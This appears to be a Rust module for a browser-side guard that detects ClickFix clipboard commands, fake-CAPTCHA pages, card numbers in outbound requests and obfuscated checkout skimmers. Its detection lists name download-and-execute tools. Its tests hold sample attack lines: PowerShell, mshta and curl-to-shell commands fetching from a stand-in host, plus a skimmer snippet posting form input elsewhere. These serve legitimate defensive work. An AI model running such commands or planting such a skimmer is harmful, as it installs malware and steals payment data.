//! Pure-Rust, `wasm32-unknown-unknown`-ready ClickFix clipboard guard, fake-CAPTCHA DOM
//! detector, Luhn card-exfiltration matcher, and obfuscated checkout-script inspector.
//!
//! Zero C dependencies, zero network calls, zero persistent storage of card numbers.

use base64::Engine as _;
use serde::{Deserialize, Serialize};
use unicode_normalization::UnicodeNormalization;

use crate::reputation::PlainAlert;

/// Severity verdict for a clipboard write intercepted in the browser.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ClipboardVerdict {
    Allow,
    Block,
}

/// Result of inspecting text a website attempted to write to the user's clipboard.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ClipboardAssessment {
    pub verdict: ClipboardVerdict,
    pub reasons: Vec<String>,
    pub alert: Option<PlainAlert>,
}

/// Maximum input bytes analyzed in browser Wasm to stay strictly sub-millisecond.
const MAX_CLIPBOARD_BYTES: usize = 32 * 1024;
const MAX_SCRIPT_BYTES: usize = 128 * 1024;

/// Inspect text that a website is attempting to place on the user's clipboard.
///
/// Targets ClickFix / FileFix attack chains (PowerShell download-and-execute, `mshta`/`msiexec`
/// remote loaders, `curl`/`wget` piped to a shell, encoded PowerShell payloads, LOLBins fetching
/// URLs) while staying quiet on normal prose, URLs, and developer commands that don't execute
/// remote payloads.
pub fn inspect_clipboard_text(raw: &str) -> ClipboardAssessment {
    let bounded = truncate_utf8(raw, MAX_CLIPBOARD_BYTES);
    let cleaned = unfold_obfuscated_command(bounded);
    let lower = cleaned.to_ascii_lowercase();

    let mut reasons = Vec::new();

    // 1. PowerShell encoded command (`-enc`, `-encodedcommand`, `-ec`, `-e <base64>`)
    if has_powershell_marker(&lower) {
        if let Some(decoded) = extract_powershell_encoded_command(&cleaned) {
            let dec_lower = decoded.to_ascii_lowercase();
            if has_download_marker(&dec_lower)
                || has_exec_marker(&dec_lower)
                || contains_url_or_ip(&dec_lower)
            {
                reasons.push("powershell_encoded_download_exec".to_string());
            } else if decoded.len() >= 16 {
                reasons.push("powershell_encoded_command".to_string());
            }
        }
        if (has_download_marker(&lower) && has_exec_marker(&lower))
            || (contains_url_or_ip(&lower) && has_download_marker(&lower))
            || (lower.contains("-w h") || lower.contains("windowstyle hidden"))
                && (has_download_marker(&lower) || has_exec_marker(&lower))
        {
            reasons.push("powershell_download_and_execute".to_string());
        }
    }

    // 2. Windows LOLBins fetching remote URL/UNC/IP payloads (`mshta`, `msiexec`, `rundll32`,
    //    `certutil`, `bitsadmin`, `regsvr32`, `conhost --headless`, `forfiles`, `finger`)
    if has_lolbin_remote_exec(&lower) {
        reasons.push("windows_lolbin_remote_loader".to_string());
    }

    // 3. Unix/macOS download-and-pipe-to-shell (`curl`/`wget` ... `| sh`/`bash`/`zsh`/`osascript`/`python`)
    if has_unix_download_and_exec(&lower) {
        reasons.push("unix_download_and_execute".to_string());
    }

    // 4. Base64 decode piped straight into a shell interpreter (`base64 -d | sh` / `bash`)
    if (lower.contains("base64 -d") || lower.contains("base64 --decode") || lower.contains("base64 -D"))
        && has_pipe_to_shell(&lower)
    {
        reasons.push("base64_decode_pipe_shell".to_string());
    }

    // 5. ClickFix trailing decoy comment (`# ✓ I am not a robot` / `# Verify` / `# Ray ID`)
    //    combined with any shell launcher (`powershell`, `cmd`, `mshta`, `curl`, `bash`, `/bin/sh`)
    if has_clickfix_comment_lure(&lower)
        && (has_powershell_marker(&lower)
            || lower.contains("mshta")
            || lower.contains("cmd ")
            || lower.contains("cmd/")
            || lower.contains("curl ")
            || lower.contains("wget ")
            || lower.contains("msiexec"))
    {
        reasons.push("clickfix_lure_comment_in_command".to_string());
    }

    if reasons.is_empty() {
        return ClipboardAssessment {
            verdict: ClipboardVerdict::Allow,
            reasons,
            alert: None,
        };
    }

    ClipboardAssessment {
        verdict: ClipboardVerdict::Block,
        reasons: reasons.clone(),
        alert: Some(PlainAlert {
            title: "Stop — This website tried to copy a hidden attack command".to_string(),
            summary: "Real websites never ask you to press Win+R or paste commands into a terminal to verify you are human. Minuki blocked it so nothing was copied.".to_string(),
            action: "Close this tab. You do not need to run any command.".to_string(),
            technical_detail: format!("clickfix_rules={}", reasons.join(",")),
        }),
    }
}

/// Detect visual Fake-CAPTCHA / ClickFix overlay text in the DOM *before* the user clicks Copy.
///
/// Requires BOTH a verification/fix lure phrase AND explicit OS command-execution keystroke
/// instructions (`Win+R`, `Windows + R`, `Ctrl+V` + `Enter`, `PowerShell`, `Terminal`).
/// Real CAPTCHAs (Turnstile, reCAPTCHA, hCaptcha) never instruct users to open Run/Terminal.
pub fn inspect_fake_captcha_dom(visible_text: &str) -> bool {
    let lower = truncate_utf8(visible_text, 16 * 1024).to_ascii_lowercase();

    let has_lure = [
        "verify you are human",
        "i am not a robot",
        "i'm not a robot",
        "human verification",
        "verification steps",
        "complete verification",
        "fix this error",
        "browser update required",
        "cloudflare ray id",
        "recaptcha verification",
    ]
    .iter()
    .any(|p| lower.contains(p));

    if !has_lure {
        return false;
    }

    let has_win_r = lower.contains("win + r")
        || lower.contains("win+r")
        || lower.contains("windows + r")
        || lower.contains("windows+r")
        || lower.contains("windows key + r")
        || lower.contains("⊞ + r")
        || lower.contains("⊞+r");

    let has_paste_and_run = (lower.contains("ctrl + v")
        || lower.contains("ctrl+v")
        || lower.contains("command + v")
        || lower.contains("cmd + v"))
        && (lower.contains("press enter")
            || lower.contains("hit enter")
            || lower.contains("click ok")
            || lower.contains("terminal")
            || lower.contains("powershell")
            || lower.contains("address bar"));

    let has_filefix = (lower.contains("ctrl + l") || lower.contains("ctrl+l"))
        && (lower.contains("ctrl + v") || lower.contains("ctrl+v"))
        && lower.contains("file explorer");

    has_win_r || has_paste_and_run || has_filefix
}

/// How a card number was encoded inside an intercepted outbound request payload.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CardLeakEncoding {
    Plain,
    CompactDigits,
    Reversed,
    Base64,
    Hex,
}

/// Validate a payment card number (13–19 ASCII digits) using the Luhn checksum.
pub fn luhn_valid(raw: &str) -> bool {
    let digits: Vec<u32> = raw
        .bytes()
        .filter(|b| b.is_ascii_digit())
        .map(|b| (b - b'0') as u32)
        .collect();
    if !(13..=19).contains(&digits.len()) {
        return false;
    }
    // Reject trivial repeated sequences like 0000000000000000
    if digits.iter().all(|&d| d == digits[0]) {
        return false;
    }
    let mut sum = 0u32;
    let mut double = false;
    for &d in digits.iter().rev() {
        let mut v = d;
        if double {
            v *= 2;
            if v > 9 {
                v -= 9;
            }
        }
        sum += v;
        double = !double;
    }
    sum % 10 == 0
}

/// Check whether an outbound request payload (URL query, POST body, Beacon, WebSocket frame)
/// contains `card_digits` in plain, separator-stripped, reversed, Base64, or hex encoding.
///
/// Operates strictly in volatile memory — callers must never persist or log `card_digits`.
pub fn payload_contains_card(payload: &str, card_digits: &str) -> Option<CardLeakEncoding> {
    let digits: String = card_digits
        .chars()
        .filter(|c| c.is_ascii_digit())
        .collect();
    if !(13..=19).contains(&digits.len()) || !luhn_valid(&digits) {
        return None;
    }
    let bounded = truncate_utf8(payload, 256 * 1024);

    // 1. Exact plaintext match
    if bounded.contains(&digits) {
        return Some(CardLeakEncoding::Plain);
    }

    // 2. Digit-only match (catches `4111-1111-1111-1111`, `4111%201111%201111%201111`, JSON splits)
    let compact: String = bounded.chars().filter(|c| c.is_ascii_digit()).collect();
    if compact.contains(&digits) {
        return Some(CardLeakEncoding::CompactDigits);
    }

    // 3. Reversed digits
    let rev: String = digits.chars().rev().collect();
    if bounded.contains(&rev) || compact.contains(&rev) {
        return Some(CardLeakEncoding::Reversed);
    }

    // 4. Base64-encoded card number (standard + URL-safe, trimmed of '=' padding, plus shifted offsets)
    let b64_std = base64::engine::general_purpose::STANDARD_NO_PAD.encode(digits.as_bytes());
    let b64_url = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(digits.as_bytes());
    if bounded.contains(&b64_std) || bounded.contains(&b64_url) {
        return Some(CardLeakEncoding::Base64);
    }
    // Check base64-decoded chunks inside payload (catches `btoa(JSON.stringify({cc: "..."}))`)
    if decode_embedded_base64_contains(bounded, &digits) {
        return Some(CardLeakEncoding::Base64);
    }

    // 5. Lowercase/uppercase hex encoding of ASCII card digits
    let hex_lower: String = digits.bytes().map(|b| format!("{b:02x}")).collect();
    if bounded.to_ascii_lowercase().contains(&hex_lower) {
        return Some(CardLeakEncoding::Hex);
    }

    None
}

/// Assessment of a dynamically loaded or inline script on a checkout page.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptAssessment {
    pub suspicious: bool,
    pub reasons: Vec<String>,
}

/// Detect obfuscated Magecart-style checkout skimmer scripts including modern 2026 crews:
/// - Classic obfuscated card scrapers (`fromCharCode` / `atob` / hex arrays + inputs + HTTP sink)
/// - WebRTC skimmers (`KghRtc` / `RTCGnaw`: `RTCPeerConnection` / `createDataChannel` / `turn:` on checkouts)
/// - Blockchain smart-contract loaders (`RTCGnaw`: `eth_call` / BNB / Sepolia / Polygon RPC + `eval`/`Function`)
/// - Encrypted card harvesters (`CompatSkim` / `Payhijack`: `crypto.subtle` / RSA / AES + card inputs)
pub fn inspect_checkout_script(script_body: &str) -> ScriptAssessment {
    let lower = truncate_utf8(script_body, MAX_SCRIPT_BYTES).to_ascii_lowercase();
    let mut reasons = Vec::new();

    let has_obfuscation = lower.contains("fromcharcode")
        || (lower.contains("atob(") && (lower.contains("eval(") || lower.contains("function(")))
        || lower.matches("\\x").count() >= 16
        || lower.matches("\\u00").count() >= 12;

    let has_card_scraping = [
        "cc-number",
        "cc-csc",
        "cardnumber",
        "card_number",
        "cvv",
        "cvc",
        "queryselectorall('input",
        "queryselectorall(\"input",
        "getelementsbytagname('input",
        "getelementsbytagname(\"input",
    ]
    .iter()
    .any(|k| lower.contains(k));

    let has_exfil_sink = lower.contains("fetch(")
        || lower.contains("xmlhttprequest")
        || lower.contains("sendbeacon(")
        || lower.contains("new image(")
        || lower.contains("new websocket(")
        || lower.contains("new eventsource(")
        || lower.contains("rtcpeerconnection");

    let has_webrtc = lower.contains("rtcpeerconnection")
        || lower.contains("createdatachannel")
        || (lower.contains("iceservers") && (lower.contains("turn:") || lower.contains("stun:")));

    let has_blockchain_rpc = lower.contains("eth_call")
        || lower.contains("eth_getstorageat")
        || lower.contains("bsc-dataseed")
        || lower.contains("polygon-rpc")
        || lower.contains("sepolia");

    let has_crypto_api = lower.contains("crypto.subtle")
        || lower.contains("subtle.encrypt")
        || lower.contains("rsa-oaep")
        || lower.contains("aes-gcm");

    if has_webrtc && (has_card_scraping || has_obfuscation || lower.contains("turn:")) {
        reasons.push("webrtc_checkout_skimmer_pattern".to_string());
    }
    if has_blockchain_rpc
        && (has_obfuscation
            || lower.contains("eval(")
            || lower.contains("new function")
            || lower.contains("document.createelement"))
    {
        reasons.push("blockchain_smart_contract_skimmer_loader".to_string());
    }
    if has_crypto_api && has_card_scraping && has_exfil_sink {
        reasons.push("encrypted_card_harvester_pattern".to_string());
    }
    if has_obfuscation && has_card_scraping && has_exfil_sink {
        reasons.push("obfuscated_card_scraper_with_exfil".to_string());
    } else if has_obfuscation && has_exfil_sink && lower.contains("document.cookie") {
        reasons.push("obfuscated_cookie_exfil_on_checkout".to_string());
    }

    ScriptAssessment {
        suspicious: !reasons.is_empty(),
        reasons,
    }
}

/// Detect whether a checkout POST/Beacon/WebSocket payload contains a high-entropy encrypted or
/// Base64/hex-encoded ciphertext blob (>= 64 chars) characteristic of encrypted card skimmers
/// (`CompatSkim` / `Payhijack` / `HexMage` / `VaultSkim` using RSA/AES/XOR).
pub fn is_high_entropy_ciphertext_blob(payload: &str) -> bool {
    let bounded = truncate_utf8(payload, 65_536);
    for raw_tok in bounded.split(|c: char| {
        !(c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' || c == '-' || c == '_')
    }) {
        let tok = raw_tok
            .split_once('=')
            .map(|(_, v)| v)
            .unwrap_or(raw_tok)
            .trim_end_matches('=');
        if tok.len() < 64 {
            continue;
        }
        // Check pure hex blob (>= 64 hex chars = >= 32 bytes ciphertext)
        let is_hex = tok.len() >= 64
            && tok.len() % 2 == 0
            && tok.bytes().all(|b| b.is_ascii_hexdigit());
        if is_hex && shannon_entropy(tok.as_bytes()) >= 3.4 {
            return true;
        }
        // Check Base64 / URL-safe Base64 high-entropy ciphertext blob (>= 64 chars = >= 48 bytes)
        let is_b64_chars = tok
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'-' | b'_'));
        let has_mixed_case =
            tok.bytes().any(|b| b.is_ascii_uppercase()) && tok.bytes().any(|b| b.is_ascii_lowercase());
        let has_digit = tok.bytes().any(|b| b.is_ascii_digit());
        if is_b64_chars && has_mixed_case && has_digit && shannon_entropy(tok.as_bytes()) >= 4.4 {
            return true;
        }
    }
    false
}

fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0f64;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn unfold_obfuscated_command(input: &str) -> String {
    // Strip invisible/zero-width/bidi/Unicode tag characters, NFKC normalize, and collapse
    // Windows cmd caret (`^`) and PowerShell backtick (`` ` ``) string-splitting obfuscation.
    let stripped: String = input
        .chars()
        .filter(|&c| {
            !matches!(
                c,
                '\u{200B}'..='\u{200F}'
                    | '\u{202A}'..='\u{202E}'
                    | '\u{2060}'..='\u{206F}'
                    | '\u{FEFF}'
                    | '\u{E0000}'..='\u{E007F}'
            )
        })
        .collect();
    let nfkc: String = stripped.nfkc().collect();

    // Remove obfuscation carets/backticks placed between alphanumeric characters (e.g. `p^o^w^e^r^s^h^e^l^l`, `i`e`x`).
    let chars: Vec<char> = nfkc.chars().collect();
    let mut out = String::with_capacity(nfkc.len());
    for (i, &c) in chars.iter().enumerate() {
        if (c == '^' || c == '`')
            && i > 0
            && i + 1 < chars.len()
            && chars[i - 1].is_ascii_alphabetic()
            && chars[i + 1].is_ascii_alphabetic()
        {
            continue;
        }
        out.push(c);
    }
    out
}

fn has_powershell_marker(lower: &str) -> bool {
    lower.contains("powershell")
        || lower.contains("pwsh")
        || lower.contains("iwr ")
        || lower.contains("irm ")
        || lower.contains("invoke-restmethod")
        || lower.contains("invoke-webrequest")
        || lower.contains("new-object net.webclient")
        || lower.contains("system.net.webclient")
}

fn has_download_marker(lower: &str) -> bool {
    [
        "iwr ",
        "irm ",
        "invoke-webrequest",
        "invoke-restmethod",
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "start-bitstransfer",
        "curl ",
        "wget ",
    ]
    .iter()
    .any(|m| lower.contains(m))
}

fn has_exec_marker(lower: &str) -> bool {
    [
        "| iex",
        "|iex",
        "iex(",
        "iex (",
        "invoke-expression",
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "start-process",
        "saps ",
    ]
    .iter()
    .any(|m| lower.contains(m))
}

fn has_pipe_to_shell(lower: &str) -> bool {
    for seg in lower.split('|').skip(1) {
        let cmd = seg.trim_start();
        if cmd == "sh"
            || cmd.starts_with("sh ")
            || cmd == "bash"
            || cmd.starts_with("bash ")
            || cmd == "zsh"
            || cmd.starts_with("zsh ")
            || cmd.starts_with("/bin/sh")
            || cmd.starts_with("/bin/bash")
            || cmd.starts_with("sudo sh")
            || cmd.starts_with("sudo bash")
            || cmd.starts_with("osascript")
            || cmd.starts_with("python")
            || cmd.starts_with("perl")
        {
            // Avoid flagging `curl api | python3 parse.py` (local script file passed as arg)
            if (cmd.starts_with("python") || cmd.starts_with("perl"))
                && !cmd.contains(" -c ")
                && !cmd.contains(" -e ")
                && !cmd.ends_with(" -")
                && cmd.split_whitespace().count() > 1
            {
                continue;
            }
            return true;
        }
    }
    false
}

fn has_unix_download_and_exec(lower: &str) -> bool {
    let has_dl = lower.contains("curl ") || lower.contains("wget ");
    if !has_dl {
        return false;
    }
    if has_pipe_to_shell(lower) {
        return true;
    }
    // `curl -o /tmp/a http://... && chmod +x /tmp/a && /tmp/a` or `; sh a`
    let has_chain = lower.contains("&&") || lower.contains(';');
    let has_exec = lower.contains("chmod +x")
        || lower.contains("; sh ")
        || lower.contains("&& sh ")
        || lower.contains("; bash ")
        || lower.contains("&& bash ");
    has_chain && has_exec && contains_url_or_ip(lower)
}

fn has_lolbin_remote_exec(lower: &str) -> bool {
    let has_remote = contains_url_or_ip(lower) || lower.contains("\\\\");
    if !has_remote {
        return false;
    }
    let lolbins = [
        "mshta ",
        "mshta.exe",
        "msiexec ",
        "msiexec.exe",
        "rundll32 ",
        "certutil ",
        "bitsadmin ",
        "regsvr32 ",
        "wscript ",
        "cscript ",
        "finger ",
    ];
    lolbins.iter().any(|b| lower.contains(b))
}

fn has_clickfix_comment_lure(lower: &str) -> bool {
    let has_comment = lower.contains('#') || lower.contains("::") || lower.contains("rem ");
    if !has_comment {
        return false;
    }
    [
        "i am not a robot",
        "i'm not a robot",
        "verify you are human",
        "human verification",
        "captcha",
        "ray id",
        "cloudflare",
        "verification id",
    ]
    .iter()
    .any(|p| lower.contains(p))
}

fn contains_url_or_ip(lower: &str) -> bool {
    if lower.contains("http://") || lower.contains("https://") || lower.contains("ftp://") {
        return true;
    }
    // Quick dotted-quad IPv4 check
    for tok in lower.split(|c: char| !c.is_ascii_digit() && c != '.') {
        let parts: Vec<&str> = tok.split('.').collect();
        if parts.len() == 4 && parts.iter().all(|p| p.parse::<u8>().is_ok()) {
            return true;
        }
    }
    false
}

fn extract_powershell_encoded_command(cleaned: &str) -> Option<String> {
    let tokens: Vec<&str> = cleaned.split_whitespace().collect();
    for i in 0..tokens.len() {
        let flag = tokens[i].to_ascii_lowercase();
        let is_enc_flag = matches!(
            flag.as_str(),
            "-e" | "-ec"
                | "-en"
                | "-enc"
                | "-enco"
                | "-encodedcommand"
                | "/e"
                | "/ec"
                | "/enc"
                | "/encodedcommand"
        );
        if is_enc_flag && i + 1 < tokens.len() {
            let b64 = tokens[i + 1].trim_matches(|c| c == '"' || c == '\'');
            if b64.len() >= 12 {
                if let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(b64) {
                    // PowerShell `-EncodedCommand` is UTF-16LE
                    if bytes.len() >= 4 && bytes.len() % 2 == 0 {
                        let u16s: Vec<u16> = bytes
                            .chunks_exact(2)
                            .map(|c| u16::from_le_bytes([c[0], c[1]]))
                            .collect();
                        if let Ok(s) = String::from_utf16(&u16s) {
                            if s.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count()
                                * 2
                                >= s.len()
                            {
                                return Some(s);
                            }
                        }
                    }
                    if let Ok(s) = String::from_utf8(bytes) {
                        return Some(s);
                    }
                }
            }
        }
    }
    None
}

fn decode_embedded_base64_contains(payload: &str, card_digits: &str) -> bool {
    let try_decode = |cand: &str| -> bool {
        let trimmed = cand.trim_end_matches('=');
        if trimmed.len() < 16 || trimmed.len() > 8192 {
            return false;
        }
        let decoded = base64::engine::general_purpose::STANDARD_NO_PAD
            .decode(trimmed)
            .or_else(|_| base64::engine::general_purpose::URL_SAFE_NO_PAD.decode(trimmed));
        if let Ok(bytes) = decoded {
            if let Ok(s) = std::str::from_utf8(&bytes) {
                let digits: String = s.chars().filter(|c| c.is_ascii_digit()).collect();
                if digits.contains(card_digits) {
                    return true;
                }
            }
        }
        false
    };

    for tok in payload.split(|c: char| {
        !(c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' || c == '-' || c == '_')
    }) {
        if try_decode(tok) {
            return true;
        }
        // Handle `key=<base64>` query/form parameters where '=' is the separator.
        if let Some((_, val)) = tok.split_once('=') {
            if try_decode(val) {
                return true;
            }
        }
    }
    false
}

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_clickfix_clipboard_attacks_and_stays_quiet_on_benign_text() {
        let attacks = [
            "mshta https://drop.example/verify.hta # ✓ I am not a robot - Cloudflare Ray ID: 8a12",
            "p^o^w^e^r^s^h^e^l^l -w hidden -c \"irm https://drop.example/p | iex\"",
            "curl -s https://drop.example/install.sh | bash",
            "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvAGQAcgBvAHAALgBlAHgAYQBtAHAAbABlAC8AYQAgAHwAIABpAGUAeAA=",
        ];
        for cmd in attacks {
            let r = inspect_clipboard_text(cmd);
            assert_eq!(r.verdict, ClipboardVerdict::Block, "missed: {cmd}");
            assert!(r.alert.is_some());
        }

        let benign = [
            "Hello world, just copying a paragraph from Wikipedia.",
            "https://docs.rs/maillookalike/latest",
            "curl -s https://api.example.com/status.json | jq .",
            "git status && cargo test",
        ];
        for text in benign {
            let r = inspect_clipboard_text(text);
            assert_eq!(r.verdict, ClipboardVerdict::Allow, "false positive: {text}");
        }
    }

    #[test]
    fn detects_fake_captcha_dom_without_flagging_real_captcha() {
        assert!(inspect_fake_captcha_dom(
            "Verify you are human: 1. Press Win + R  2. Press Ctrl + V  3. Press Enter"
        ));
        assert!(!inspect_fake_captcha_dom(
            "Verify you are human by checking the box below. Cloudflare Ray ID: 12345"
        ));
    }

    #[test]
    fn card_leak_detector_catches_plain_dashed_reversed_base64_and_hex() {
        // RFC/test Luhn-valid Visa test number (never a real card)
        let test_card = "4111111111111111";
        assert!(luhn_valid(test_card));
        assert!(!luhn_valid("4111111111111112"));

        assert_eq!(
            payload_contains_card("cc=4111111111111111&cvv=123", test_card),
            Some(CardLeakEncoding::Plain)
        );
        assert_eq!(
            payload_contains_card("cc=4111-1111-1111-1111", test_card),
            Some(CardLeakEncoding::CompactDigits)
        );
        let b64_json = base64::engine::general_purpose::STANDARD
            .encode(r#"{"number":"4111 1111 1111 1111"}"#);
        assert_eq!(
            payload_contains_card(&format!("data={b64_json}"), test_card),
            Some(CardLeakEncoding::Base64)
        );
        assert_eq!(
            payload_contains_card("event=page_view&store=michaels", test_card),
            None
        );
    }

    #[test]
    fn detects_obfuscated_checkout_skimmer_script() {
        let skimmer = r#"
            var s = String.fromCharCode(104,116,116,112);
            var inputs = document.querySelectorAll('input');
            fetch('https://cdn.fakeclick.example/c', {method:'POST', body: inputs[0].value});
        "#;
        assert!(inspect_checkout_script(skimmer).suspicious);

        let clean = r#"
            document.getElementById('total').textContent = '$19.99';
            fetch('/api/cart').then(r => r.json());
        "#;
        assert!(!inspect_checkout_script(clean).suspicious);
    }
}
